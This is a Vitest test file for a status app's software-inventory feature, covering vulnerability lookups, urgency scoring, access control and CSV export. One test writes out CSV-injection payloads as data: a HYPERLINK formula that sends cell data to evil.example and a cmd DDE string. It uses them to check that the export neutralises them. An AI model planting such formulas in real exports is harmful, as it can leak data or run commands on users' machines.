import { once } from 'node:events';
import { readFileSync } from 'node:fs';
import { type Server, createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { fileURLToPath } from 'node:url';
import type { Overview, ServiceDetail, SoftwareDetail, SoftwareInventory } from '@heartline/shared';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { parseConfig } from '../src/config/load.ts';
import { interpretPluginOutput } from '../src/checks/plugins.ts';
import { type Harness, ADMIN, harness } from './helpers.ts';

const fixture = (name: string) =>
  readFileSync(fileURLToPath(new URL(`./fixtures/intel/${name}`, import.meta.url)), 'utf8');

/** Routes intel requests to fixtures; `fail` makes every source unreachable. */
function intelFetch(state: { fail: boolean; calls: string[]; osv: unknown[]; eol: string | null }) {
  return async (url: string | URL | Request, init?: RequestInit): Promise<Response | undefined> => {
    const u = new URL(String(url));
    if (u.hostname === 'api.github.com') {
      state.calls.push(u.hostname + u.pathname);
      if (u.pathname.endsWith('/releases')) return new Response('[]', { status: 200 });
      return new Response(fixture('github-tags.json'), { status: 200 });
    }
    if (!['api.osv.dev', 'services.nvd.nist.gov', 'endoflife.date', 'www.cisa.gov'].includes(u.hostname))
      return undefined;
    state.calls.push(u.hostname + u.pathname);
    if (state.fail) return new Response('nope', { status: 503 });
    const json = (body: string) =>
      new Response(body, { status: 200, headers: { 'content-type': 'application/json' } });
    if (u.hostname === 'api.osv.dev') {
      state.osv.push(JSON.parse(String(init?.body)));
      return json(fixture('osv-query-gitea.json'));
    }
    // NVD knows MinIO releases by their date alone, in lower case.
    if (u.searchParams.get('cpeName')?.startsWith('cpe:2.3:a:minio:minio:2023-01-01t00-00-00z:'))
      return json(fixture('nvd-minio.json'));
    if (u.hostname === 'services.nvd.nist.gov') return json(fixture('nvd-gitea.json'));
    if (u.hostname === 'endoflife.date') return json(state.eol ?? fixture('eol-gitea.json'));
    return json(fixture('kev.json'));
  };
}

const CONFIG = (extra = '') => `
site: { title: Test status, timezone: UTC${extra} }
groups:
  - name: Code
    monitors:
      - id: git
        name: Gitea
        type: http
        url: "http://127.0.0.1:1/"
        notify: [teams]
        software: { product: gitea, version: { static: "1.22.0" } }
      - id: plain
        name: Plain
        type: tcp
        host: 127.0.0.1
        port: 1
notifiers:
  - { id: teams, type: teams, webhookUrl: "https://hooks.example/teams" }
auth:
  users:
    - { email: ${ADMIN.email}, name: Admin, password: ${ADMIN.password}, role: admin }
`;

let h: Harness;
const state = { fail: false, calls: [] as string[], osv: [] as unknown[], eol: null as string | null };
/** The endoflife.date answer once Gitea 1.25 is out. */
const EOL_1_25 = JSON.stringify([
  { cycle: '1.25', releaseDate: '2025-11-20', eol: false, latest: '1.25.0' },
  ...(JSON.parse(fixture('eol-gitea.json')) as unknown[]),
]);
beforeEach(async () => {
  state.fail = false;
  state.calls = [];
  state.osv = [];
  state.eol = null;
  h = await harness(CONFIG(), { fetchImpl: intelFetch(state), env: { nvdApiKey: 'test-key' } });
});
afterEach(async () => {
  await h.close();
});

describe('software inventory', () => {
  it('probes a static version, looks up intel and scores urgency', async () => {
    const cookie = await h.login();
    const res = await h.request('/api/v1/admin/monitors/git/software/refresh', { method: 'POST', cookie });
    expect(res.status).toBe(200);
    const d = (await res.json()) as SoftwareDetail;
    expect(d).toMatchObject({
      serviceId: 'git',
      product: 'gitea',
      productName: 'Gitea',
      version: '1.22.0',
      versionSource: 'static',
      latest: '1.24.6',
      latestInCycle: '1.22.6',
      cycle: '1.22',
      eol: '2025-03-01',
      eolReached: true,
      urgency: 'critical',
      intelError: null,
    });
    expect(d.vulnerabilities.map((v) => v.id)).toEqual(['CVE-2025-10001', 'GO-2025-4242']);
    expect(d.vulnerabilities[0]).toMatchObject({
      kev: true,
      score: 9.8,
      severity: 'critical',
      fixedIn: '1.22.3',
      sources: ['osv', 'nvd'],
      urls: { nvd: 'https://nvd.nist.gov/vuln/detail/CVE-2025-10001' },
    });
    expect(d.vulns).toEqual({ critical: 1, high: 0, medium: 1, low: 0, unknown: 0 });
    expect(d.reasons[0]).toBe('CVE-2025-10001 (CVSS 9.8, actively exploited) fixed in 1.22.3');
    expect(d.reasons).toContain('release cycle 1.22 is end-of-life since 2025-03-01');
    expect(state.calls).toEqual(
      expect.arrayContaining([
        'endoflife.date/api/gitea.json',
        'api.osv.dev/v1/query',
        'services.nvd.nist.gov/rest/json/cves/2.0',
      ]),
    );
    expect(state.osv).toEqual([
      { package: { ecosystem: 'Go', name: 'code.gitea.io/gitea' }, version: '1.22.0' },
    ]);

    // One notification for the new critical findings, none on the next (unchanged) refresh.
    const notifications = h.sent.filter((s) => s.url === 'https://hooks.example/teams');
    expect(notifications).toHaveLength(1);
    expect(JSON.stringify(notifications[0]?.body)).toContain('Gitea: 2 new vulnerabilities (critical)');
    state.calls = [];
    await h.request('/api/v1/admin/monitors/git/software/refresh', { method: 'POST', cookie });
    expect(h.sent.filter((s) => s.url === 'https://hooks.example/teams')).toHaveLength(1);

    const inv = (await (await h.request('/api/v1/software', { cookie })).json()) as SoftwareInventory;
    expect(inv.totals.critical).toBe(1);
    expect(inv.services).toHaveLength(1);
    expect(inv.services[0]).toMatchObject({ serviceId: 'git', urgency: 'critical' });
    expect(inv.services[0]).not.toHaveProperty('vulnerabilities');

    const csv = await (await h.request('/api/v1/software/report.csv', { cookie })).text();
    expect(csv.split('\n')[0]).toBe(
      'service,product,version,latest,cycle,eol,urgency,score,critical,high,medium,low,unknown,top_reason',
    );
    expect(csv).toContain('git,gitea,1.22.0,1.24.6,1.22,2025-03-01,critical');

    const o = (await (await h.request('/api/v1/overview?days=7', { cookie })).json()) as Overview;
    expect(o.security).toEqual({ critical: 1, high: 0 });
    expect(o.groups[0]?.services[0]?.software).toMatchObject({ version: '1.22.0', urgency: 'critical' });
    expect(o.groups[0]?.services[1]?.software).toBeNull();
  });

  it('hides everything from anonymous visitors unless showVersions is on, and never shows vulnerabilities', async () => {
    const cookie = await h.login();
    await h.request('/api/v1/admin/monitors/git/software/refresh', { method: 'POST', cookie });

    expect((await h.request('/api/v1/software')).status).toBe(401);
    expect((await h.request('/api/v1/services/git/software')).status).toBe(401);
    let d = (await (await h.request('/api/v1/services/git?days=7')).json()) as ServiceDetail;
    expect(d.software).toBeNull();
    let o = (await (await h.request('/api/v1/overview?days=7')).json()) as Overview;
    expect(o.security).toBeNull();

    await h.runtime.applyConfig(parseConfig(CONFIG(', showVersions: true'), {}));
    d = (await (await h.request('/api/v1/services/git?days=7')).json()) as ServiceDetail;
    expect(d.software).toMatchObject({
      version: '1.22.0',
      latest: '1.24.6',
      urgency: null,
      score: null,
      vulns: null,
    });
    const sw = (await (await h.request('/api/v1/services/git/software')).json()) as SoftwareDetail;
    expect(sw.vulnerabilities).toEqual([]);
    expect(sw.reasons).toEqual([]);
    const inv = (await (await h.request('/api/v1/software')).json()) as SoftwareInventory;
    expect(inv.services[0]?.urgency).toBeNull();
    o = (await (await h.request('/api/v1/overview?days=7')).json()) as Overview;
    expect(o.security).toBeNull();
    expect(o.groups[0]?.services[0]?.software?.urgency).toBeNull();

    const badge = await h.request('/api/v1/badge/git.svg?kind=version');
    expect(badge.status).toBe(200);
    expect(await badge.text()).toContain('v1.22.0');
    expect(badge.headers.get('cache-control')).toBe('public, max-age=60');
    expect(badge.headers.get('vary')).toBe('Cookie, Authorization');
    // Signed in, the colour shows the urgency: shared caches must not keep that for anonymous visitors.
    const own = await h.request('/api/v1/badge/git.svg?kind=version', { cookie });
    expect(own.headers.get('cache-control')).toBe('private, max-age=60');

    // Signed in: everything.
    const full = (await (
      await h.request('/api/v1/services/git/software', { cookie })
    ).json()) as SoftwareDetail;
    expect(full.vulnerabilities).toHaveLength(2);
  });

  it('degrades to unknown when the sources are unreachable and keeps old findings', async () => {
    const cookie = await h.login();
    await h.request('/api/v1/admin/monitors/git/software/refresh', { method: 'POST', cookie });
    state.fail = true;
    // Fresh monitor without cached intel: everything fails.
    await h.runtime.applyConfig(
      parseConfig(
        CONFIG().replace(
          '      - id: plain',
          '      - { id: new, name: New, type: http, url: "http://127.0.0.1:1/", software: { product: gitea, version: { static: "1.23.1" } } }\n      - id: plain',
        ),
        {},
      ),
    );
    const res = await h.request('/api/v1/admin/monitors/new/software/refresh', { method: 'POST', cookie });
    expect(res.status).toBe(200);
    const d = (await res.json()) as SoftwareDetail;
    expect(d.urgency).toBe('unknown');
    expect(d.intelError).toMatch(/osv: HTTP 503/);
    expect(d.reasons[0]).toBe('vulnerability data unavailable');
    // The already-known service keeps its findings from the cache.
    const old = (await (
      await h.request('/api/v1/admin/monitors/git/software/refresh', { method: 'POST', cookie })
    ).json()) as SoftwareDetail;
    expect(old.vulnerabilities).toHaveLength(2);
    expect(old.urgency).toBe('critical');
  });

  it('says how to check a product only NVD knows', async () => {
    await h.close();
    h = await harness(CONFIG(), { fetchImpl: intelFetch(state) });
    const cookie = await h.login();
    const res = await h.request('/api/v1/admin/monitors', {
      method: 'POST',
      cookie,
      json: {
        group: 'Code',
        spec: {
          id: 'forge',
          name: 'Forge',
          type: 'http',
          url: 'http://127.0.0.1:1/',
          software: { product: 'forgejo', version: { static: '11.0.1' } },
        },
      },
    });
    expect(res.status).toBe(201);
    const d = (await (
      await h.request('/api/v1/admin/monitors/forge/software/refresh', { method: 'POST', cookie })
    ).json()) as SoftwareDetail;
    expect(d.reasons).toContain('no vulnerability source known for Forgejo');
    expect(d.intelError).toContain(
      'no vulnerability source for Forgejo: no OSV.dev package is known for it; turn on NVD to check it (set NVD_API_KEY or software.sources.nvd: true)',
    );
  });

  it('checks MinIO release names against NVD', async () => {
    const cookie = await h.login();
    const res = await h.request('/api/v1/admin/monitors', {
      method: 'POST',
      cookie,
      json: {
        group: 'Code',
        spec: {
          id: 's3',
          name: 'S3',
          type: 'http',
          url: 'http://127.0.0.1:1/',
          software: { product: 'minio', version: { static: 'RELEASE.2023-01-01T00-00-00Z' } },
        },
      },
    });
    expect(res.status).toBe(201);
    const d = (await (
      await h.request('/api/v1/admin/monitors/s3/software/refresh', { method: 'POST', cookie })
    ).json()) as SoftwareDetail;
    expect(d.version).toBe('RELEASE.2023-01-01T00-00-00Z');
    expect(d.vulnerabilities.map((v) => [v.id, v.fixedIn])).toEqual([
      ['CVE-2023-28432', 'RELEASE.2023-03-20T20-16-18Z'],
    ]);
    const badge = await (await h.request('/api/v1/badge/s3.svg?kind=version', { cookie })).text();
    expect(badge).toContain('>RELEASE.2023-01-01T00-00-00Z<');
  });

  it('announces version changes and refreshes immediately', async () => {
    const cookie = await h.login();
    await h.request('/api/v1/admin/monitors/git/software/refresh', { method: 'POST', cookie });
    const before = h.sent.length;
    await h.runtime.software.observeVersion('git', '1.22.6', 'probe', null);
    const texts = h.sent.slice(before).map((s) => JSON.stringify(s.body));
    expect(texts.some((t) => t.includes('Gitea updated to 1.22.6'))).toBe(true);
    const d = (await (await h.request('/api/v1/services/git/software', { cookie })).json()) as SoftwareDetail;
    expect(d).toMatchObject({ version: '1.22.6', previousVersion: '1.22.0', versionSource: 'probe' });
    // 1.22.6 is past every fix in the fixtures: no vulnerabilities, but the cycle is end-of-life.
    expect(d.vulnerabilities).toEqual([]);
    expect(d.urgency).toBe('medium');
  });

  it('keeps the software history of a monitor removed from status.yaml', async () => {
    const cookie = await h.login();
    await h.request('/api/v1/admin/monitors/git/software/refresh', { method: 'POST', cookie });
    const withoutGit = CONFIG().replace(/ {6}- id: git\n(?: {8}.*\n)+/, '');
    await h.runtime.applyConfig(parseConfig(withoutGit, {}));
    await h.runtime.scheduler.start();
    await h.runtime.software.tick();
    // Gone from the page, so it no longer counts in the overview banner.
    const o = (await (await h.request('/api/v1/overview?days=7', { cookie })).json()) as Overview;
    expect(o.security).toEqual({ critical: 0, high: 0 });

    await h.runtime.applyConfig(parseConfig(CONFIG(), {}));
    const d = (await (await h.request('/api/v1/services/git/software', { cookie })).json()) as SoftwareDetail;
    expect(d).toMatchObject({ version: '1.22.0', urgency: 'critical' });
    expect(d.vulnerabilities).toHaveLength(2);
    const history = await h.runtime.db.kysely
      .selectFrom('monitor_software_history')
      .select('version')
      .where('monitor_id', '=', 'git')
      .execute();
    expect(history).toEqual([{ version: '1.22.0' }]);
  });

  it('does not announce a stored version that only differs by how it was written', async () => {
    const cookie = await h.login();
    await h.request('/api/v1/admin/monitors/git/software/refresh', { method: 'POST', cookie });
    // As stored by a push before versions were cleaned, and pushed again as it was.
    for (const stored of ['v1.22.0', 'gitea version 1.22.0']) {
      await h.runtime.db.kysely
        .updateTable('monitor_software')
        .set({ version: stored })
        .where('monitor_id', '=', 'git')
        .execute();
      const before = h.sent.length;
      await h.runtime.software.observeVersion('git', stored, 'check', null);
      expect(h.sent.slice(before).map((s) => JSON.stringify(s.body))).not.toContainEqual(
        expect.stringContaining('updated to'),
      );
      const d = (await (
        await h.request('/api/v1/services/git/software', { cookie })
      ).json()) as SoftwareDetail;
      expect(d).toMatchObject({ version: '1.22.0', previousVersion: null });
    }
  });

  it('keeps spreadsheet formulas in the CSV export inert', async () => {
    const cookie = await h.login();
    await h.request('/api/v1/admin/monitors/git/software/refresh', { method: 'POST', cookie });
    // Pushes could store any text before versions were cleaned, and upstream data is not ours either.
    await h.runtime.db.kysely
      .updateTable('monitor_software')
      .set({
        version: '=HYPERLINK("http://evil.example/?x="&A1,"Update")',
        latest: "-2+3+cmd|' /C calc'!A0",
        cycle: '@SUM(1+1)',
      })
      .where('monitor_id', '=', 'git')
      .execute();
    const csv = await (await h.request('/api/v1/software/report.csv', { cookie })).text();
    expect(csv.split('\n')[1]).toContain(
      `git,gitea,"'=HYPERLINK(""http://evil.example/?x=""&A1,""Update"")","'-2+3+cmd|' /C calc'!A0","'@SUM(1+1)",`,
    );
  });

  it('looks up the OSV package of the running major version, and configured packages as they are', async () => {
    const cookie = await h.login();
    const create = (id: string, software: unknown) =>
      h.request('/api/v1/admin/monitors', {
        method: 'POST',
        cookie,
        json: { group: 'Code', spec: { id, name: id, type: 'http', url: 'http://127.0.0.1:1/', software } },
      });
    expect((await create('traefik', { product: 'traefik', version: { static: '2.11.0' } })).status).toBe(201);
    expect(
      (
        await create('mm', {
          product: 'mattermost',
          version: { static: '10.5.0' },
          osv: { ecosystem: 'Go', name: 'github.com/mattermost/mattermost/server/v8' },
        })
      ).status,
    ).toBe(201);
    for (const id of ['traefik', 'mm'])
      await h.request(`/api/v1/admin/monitors/${id}/software/refresh`, { method: 'POST', cookie });
    expect(state.osv).toEqual([
      { package: { ecosystem: 'Go', name: 'github.com/traefik/traefik/v2' }, version: '2.11.0' },
      { package: { ecosystem: 'Go', name: 'github.com/mattermost/mattermost/server/v8' }, version: '10.5.0' },
    ]);
  });

  it('asks the sources again on a manual refresh, once per URL, but not after a version change', async () => {
    const cookie = await h.login();
    const refresh = async () =>
      (await (
        await h.request('/api/v1/admin/monitors/git/software/refresh', { method: 'POST', cookie })
      ).json()) as SoftwareDetail;
    expect((await refresh()).latest).toBe('1.24.6');
    state.eol = EOL_1_25;
    expect((await refresh()).latest).toBe('1.25.0');

    const twin = await h.request('/api/v1/admin/monitors', {
      method: 'POST',
      cookie,
      json: {
        group: 'Code',
        spec: {
          id: 'git2',
          name: 'Gitea 2',
          type: 'http',
          url: 'http://127.0.0.1:1/',
          software: { product: 'gitea', version: { static: '1.22.0' } },
        },
      },
    });
    expect(twin.status).toBe(201);
    await h.runtime.software.probeNow(h.runtime.monitors.require('git2'));
    state.calls = [];
    await h.runtime.software.refreshAll(true);
    expect(state.calls.filter((c) => c === 'endoflife.date/api/gitea.json')).toHaveLength(1);

    state.calls = [];
    await h.runtime.software.observeVersion('git', '1.22.6', 'probe', null);
    expect(state.calls).toContain('api.osv.dev/v1/query');
    expect(state.calls).not.toContain('endoflife.date/api/gitea.json');
  });

  it('keeps source data no older than refreshEvery', async () => {
    await h.close();
    h = await harness(`${CONFIG()}software: { refreshEvery: 1h }\n`, {
      fetchImpl: intelFetch(state),
      env: { nvdApiKey: 'test-key' },
    });
    const t0 = Date.now();
    await h.runtime.software.refreshAll(false, t0);
    state.eol = EOL_1_25;
    await h.runtime.software.refreshAll(false, t0 + 2 * 3_600_000);
    const d = await h.runtime.software.detail('git');
    expect(d?.latest).toBe('1.25.0');
  });

  it('keeps source data for 15 minutes however short refreshEvery is', async () => {
    await h.close();
    h = await harness(`${CONFIG()}software: { refreshEvery: 1m }\n`, {
      fetchImpl: intelFetch(state),
      env: { nvdApiKey: 'test-key' },
    });
    const t0 = Date.now();
    await h.runtime.software.refreshAll(false, t0);
    await h.runtime.software.refreshAll(false, t0 + 2 * 60_000);
    expect(state.calls.filter((c) => c === 'endoflife.date/api/gitea.json')).toHaveLength(1);
  });

  it('rejects refreshes for services without a software block', async () => {
    const cookie = await h.login();
    const res = await h.request('/api/v1/admin/monitors/plain/software/refresh', { method: 'POST', cookie });
    expect(res.status).toBe(400);
    expect((await h.request('/api/v1/services/plain/software', { cookie })).status).toBe(404);
    const catalog = (await (await h.request('/api/v1/admin/software/catalog', { cookie })).json()) as {
      slug: string;
    }[];
    expect(catalog.some((c) => c.slug === 'gitea')).toBe(true);
    const queued = await h.request('/api/v1/admin/software/refresh', { method: 'POST', cookie });
    expect(queued.status).toBe(202);
  });
});

describe('version extraction in checks', () => {
  let http: Server;
  let base: string;
  beforeEach(async () => {
    http = createServer((req, res) => {
      res.setHeader('x-app-version', 'v3.4.5');
      if (req.url === '/api/version' || req.url === '/api/v1/version') return res.end('{"version":"1.24.3"}');
      res.end('ok');
    }).listen(0, '127.0.0.1');
    await once(http, 'listening');
    base = `http://127.0.0.1:${(http.address() as AddressInfo).port}`;
  });
  afterEach(() => http.close());

  it('reads inline versions from the check response and separate probes from the catalog path', async () => {
    const cookie = await h.login();
    const create = async (id: string, software: unknown) =>
      h.request('/api/v1/admin/monitors', {
        method: 'POST',
        cookie,
        json: { group: 'Code', spec: { id, name: id, type: 'http', url: `${base}/`, software } },
      });
    expect(
      (await create('inline', { product: 'custom-app', version: { header: 'x-app-version' } })).status,
    ).toBe(201);
    expect(
      (
        await create('probed', {
          product: 'custom-app',
          version: { url: `${base}/api/version`, json: 'version' },
        })
      ).status,
    ).toBe(201);
    expect((await create('cat', { product: 'gitea' })).status).toBe(201);

    const outcome = await h.runtime.scheduler.runNow(h.runtime.monitors.require('inline'));
    expect(outcome?.version).toBe('3.4.5');
    let d = (await (
      await h.request('/api/v1/services/inline/software', { cookie })
    ).json()) as SoftwareDetail;
    expect(d).toMatchObject({ version: '3.4.5', versionSource: 'check' });

    await h.runtime.software.probeNow(h.runtime.monitors.require('probed'));
    d = (await (await h.request('/api/v1/services/probed/software', { cookie })).json()) as SoftwareDetail;
    expect(d).toMatchObject({ version: '1.24.3', versionSource: 'probe', probeError: null });

    expect(
      (await create('fixed', { product: 'custom-app', version: { static: 'v2.0.1 (build 7)' } })).status,
    ).toBe(201);
    await h.runtime.software.probeNow(h.runtime.monitors.require('fixed'));
    d = (await (await h.request('/api/v1/services/fixed/software', { cookie })).json()) as SoftwareDetail;
    expect(d).toMatchObject({ version: '2.0.1', versionSource: 'static' });

    await h.runtime.software.probeNow(h.runtime.monitors.require('cat'));
    d = (await (await h.request('/api/v1/services/cat/software', { cookie })).json()) as SoftwareDetail;
    expect(d).toMatchObject({ version: '1.24.3', versionSource: 'probe' });
    expect(d.urgency).toBe('low');
    expect(d.reasons).toEqual(['3 patch releases behind (1.24.3 → 1.24.6)']);
  });

  it('reads the latest release from a Gitea instance and from GitHub tags', async () => {
    const cookie = await h.login();
    const gitea = createServer((req, res) => {
      res.setHeader('content-type', 'application/json');
      if (req.url?.startsWith('/api/v1/repos/nicolas/my-app/releases'))
        return res.end(fixture('gitea-releases.json'));
      if (req.url === '/version') return res.end('{"version":"1.4.0"}');
      res.statusCode = 404;
      res.end('{}');
    }).listen(0, '127.0.0.1');
    await once(gitea, 'listening');
    const giteaBase = `http://127.0.0.1:${(gitea.address() as AddressInfo).port}`;
    try {
      const res = await h.request('/api/v1/admin/monitors', {
        method: 'POST',
        cookie,
        json: {
          group: 'Code',
          spec: {
            id: 'my-app',
            name: 'My app',
            type: 'http',
            url: `${giteaBase}/version`,
            software: {
              product: 'my-app',
              version: { json: 'version' },
              releases: { gitea: giteaBase, repo: 'nicolas/my-app' },
            },
          },
        },
      });
      expect(res.status).toBe(201);
      await h.runtime.scheduler.runNow(h.runtime.monitors.require('my-app'));
      const d = (await (
        await h.request('/api/v1/services/my-app/software', { cookie })
      ).json()) as SoftwareDetail;
      expect(d).toMatchObject({
        version: '1.4.0',
        latest: '1.4.2',
        latestInCycle: '1.4.2',
        latestUrl: 'https://git.example.com/nicolas/my-app/releases/tag/v1.4.2',
        urgency: 'low',
      });
      expect(d.reasons).toEqual([
        '2 patch releases behind (1.4.0 → 1.4.2)',
        'no vulnerability source known for my-app',
      ]);
      // The reason stays short; the admin-only source error says why.
      expect(d.intelError).toContain('no vulnerability source for my-app (no OSV package or CPE known)');

      // A catalog product without an endoflife.date entry uses its GitHub repository (tags here).
      const vw = await h.request('/api/v1/admin/monitors', {
        method: 'POST',
        cookie,
        json: {
          group: 'Code',
          spec: {
            id: 'vw',
            name: 'Vaultwarden',
            type: 'http',
            url: `${giteaBase}/`,
            software: { product: 'vaultwarden', version: { static: '1.33.1' } },
          },
        },
      });
      expect(vw.status).toBe(201);
      await h.runtime.software.probeNow(h.runtime.monitors.require('vw'));
      const v = (await (
        await h.request('/api/v1/services/vw/software', { cookie })
      ).json()) as SoftwareDetail;
      expect(v).toMatchObject({
        latest: '1.33.2',
        latestUrl: 'https://github.com/dani-garcia/vaultwarden/releases/tag/1.33.2',
      });
      expect(state.calls).toContain('api.github.com/repos/dani-garcia/vaultwarden/tags');
    } finally {
      gitea.close();
    }
  });

  it('accepts a version from plugin output', () => {
    expect(interpretPluginOutput(0, '{"status":"up","version":"v16.2"}', '', 5)).toEqual({
      status: 'up',
      latencyMs: 5,
      message: null,
      version: '16.2',
    });
    expect(interpretPluginOutput(0, '{"status":"up"}', '', 5)).not.toHaveProperty('version');
  });
});
